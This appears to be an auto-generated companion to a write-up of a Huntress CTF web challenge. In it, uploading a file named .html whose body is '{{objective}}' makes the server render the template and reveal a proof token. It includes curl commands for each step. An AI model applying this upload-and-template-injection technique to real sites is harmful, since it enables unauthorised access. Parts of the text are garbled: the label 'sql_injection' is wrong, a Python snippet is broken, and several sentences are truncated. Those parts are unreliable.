# Uploading Expectations — Web Exploitation (web track day-10), played event Day 22 (2026-10-22)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F98A8CC9FB05535`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-22/web-day-10-uploading-expectations.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-22/web-day-10-uploading-expectations.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Prompt (identical in all three modes): *"The upload form has standards. Low ones. Slip your file past the bouncer and get it served from somewhere it was never meant to live."* Delivered: no file. start.json returns a targets[] array of live URLs on .2026.huntress.ctf.games. The base and Time Trial each give one target ("Target 1"); the Mastery gives three ("Target 1/2/3"), one per question, each on its own random host. Questions / answer format. Every question is the same shape, one per target: id proof-1 (Mastery also proof-2, proof-3), question *"Recover the proof from Target N."* answer_format: {"kind": "exact_text", "syntax": "Submit the exact proof recovered from this target."}, normalization: trim. So there are no author-chosen label names here. The "answer" is whatever string the exploited app emits for that target — a token of the form proof_ followed by 32 lowercase hex digits

## Concept

Prompt (identical in all three modes): *"The upload form has standards. Low ones. Slip your file past the bouncer and get it served from somewhere it was never meant to live."* Delivered: no file. start.json returns a targets[] array of live URLs on .2026.huntress.ctf.games. The base and Time Trial each give one target ("Target 1"); the Mastery gives three ("Target 1/2/3"), one per question, each on its own random host. Questions / answer format. Every question is the same shape, one per target: id proof-1 (Mastery also proof-2, proof-3), question *"Recover the proof from Target N."* answer_format: {"kind": "exact_text", "syntax": "Submit the exact proof recovered from this target."}, normalization: trim. So there are no author-chosen label names here. The "answer" is whatever string the exploited app emits for that target — a token of the form proof_ followed by 32 lowercase hex digits

## Objective

Reproduce the documented solution for Uploading Expectations — Web Exploitation (web track day-10), played event Day 22 (2026-10-22) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. What the target app looks like (base / Time Trial)
- 3. The exploit by hand
- 3. The exploit by hand (command 2)
- 3. The exploit by hand (command 3)

## Tools

curl, python, file

## Phases

### analysis: 2. What the target app looks like (base / Time Trial)

A small Go net/http app titled "File Counter · net http" (GET / landing page). It publishes its own map at GET /api/clues (JSON), which is the single most useful request: The route hex is variant-specific — in the Time Trial variant the same fields read feature_route:/action-ef679c, render_route:/internal-a0d2c4; in the Mastery Target-3 variant feature_route:/execute-c59588, render_route:/account-896b55. The *field names* and shape* are stable; only the hex changes. A solver must read the routes

Documented artifact:
GET /api/clues
{"feature_route":"/inspect-e628af","framework":"net/http",
 "preview_guide":"/preview-guide","render_route":"/result-824c5b",
 "upload_policy":"Only .txt notes with text/plain content should be accepted",
 "upload_shape":"POST JSON: filename, content, content_type"}

**Expected:** returns the stored note; it evaluates {{.

### exploitation: 3. The exploit by hand

Everything is same-origin GET/POST against the one target host. With $T set to the target URL from start.json: Step 1 — read the map. Step 2 — upload a note whose body is the single field, with an .html name. Step 3 — fetch the render path; the body is the proof. That is the entire chain: upload {{objective}} as *.html, GET it back, read the token. It is "self-proving" — the exploit's own output *is* the flag, so there is no separate decode. Why it works, and what the "bouncer" actually is. The

```bash
curl -s "$T/api/clues"        # feature_route, render_route, preview_guide
curl -s "$T/preview-guide"    # confirms: double-brace fields, objective field = `objective`
```

**Expected:** output *is* the flag, so there is no separate decode.

### exploitation: 3. The exploit by hand (command 2)

Everything is same-origin GET/POST against the one target host. With $T set to the target URL from start.json: Step 1 — read the map. Step 2 — upload a note whose body is the single field, with an .html name. Step 3 — fetch the render path; the body is the proof. That is the entire chain: upload {{objective}} as *.html, GET it back, read the token. It is "self-proving" — the exploit's own output *is* the flag, so there is no separate decode. Why it works, and what the "bouncer" actually is. The

```bash
curl -s -X POST "$T/inspect-e628af" \
  -H 'Content-Type: application/json' \
  -d '{"filename":"objproof.html","content":"{{objective}}","content_type":"text/html"}'
# -> 201 {"path":"/result-824c5b?file=objproof.html"}
```

**Expected:** output *is* the flag, so there is no separate decode.

### exploitation: 3. The exploit by hand (command 3)

Everything is same-origin GET/POST against the one target host. With $T set to the target URL from start.json: Step 1 — read the map. Step 2 — upload a note whose body is the single field, with an .html name. Step 3 — fetch the render path; the body is the proof. That is the entire chain: upload {{objective}} as *.html, GET it back, read the token. It is "self-proving" — the exploit's own output *is* the flag, so there is no separate decode. Why it works, and what the "bouncer" actually is. The

```bash
curl -s "$T/result-824c5b?file=objproof.html"
# -> proof_   (the answer; submit it verbatim under proof-1)
```

**Expected:** output *is* the flag, so there is no separate decode.

### analysis: 8. Reproduce offline

The targets are dead, so this replays *reasoning* from the saved bytes — never contact the hosts, and never run a tool in place on an attempt folder (copy it first). Use ~/huntress-ctf/.venv/bin/python. Step 2 prints the §3 table from the raw logged bytes, reproducing the one finding that mattered: the server renders HTML purely by the .html filename extension and ignores content_type entirely.

```bash
cd ~/huntress-ctf
BASE=challenges/day-10/web-exploitation-day-10-uploading-expectations

# 1. The app map and the stated bug (decode the base64 bodies the client logged)
.venv/bin/python -  not evaluated
        print(f"{up[0]:12} ct={up[1]:26} -> {'EVALUATED' if evaluated else 'literal'}")
PY

# 3. (optional) step through the Layer-1 reader's result and the timed logs
cat $BASE/web_l1/proof_hunt.jsonl                       # base: 66 reqs, no proof (POST class)
cat $BASE/mastery/web_l1/proof_hunt.jsonl               # mastery: proof-1 backup, proof-2 idor, proof-3 none
cat $BASE/verdicts.jsonl $BASE/time_trial/verdicts.jsonl $BASE/mastery/verdicts.jsonl

# To re-run the solver logic itself you would need a live target; do NOT point it at the dead
# hosts. If you ever rehearse against a fresh instance, copy the attempt first and work on the copy:
#   cp -R $BASE /tmp/upexp && .venv/bin/python solvers/web/day22_solve.py
```

## Lessons Learned

- The shipped Layer-1 reader cannot do this class. proof_hunt is GET-only apart from the
- "Slip past the bouncer" was a red herring in our variant. The natural first guess — that a
- Read /api/clues and /preview-guide before touching the upload. Both are GET, both are
- A finalized web instance returns 410 {"state":"completed"}. Both helpers wasted their run
- A Mastery may bundle different challenge types. Don't assume all N targets share the base's

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-22/web-day-10-uploading-expectations.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-22/web-day-10-uploading-expectations.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
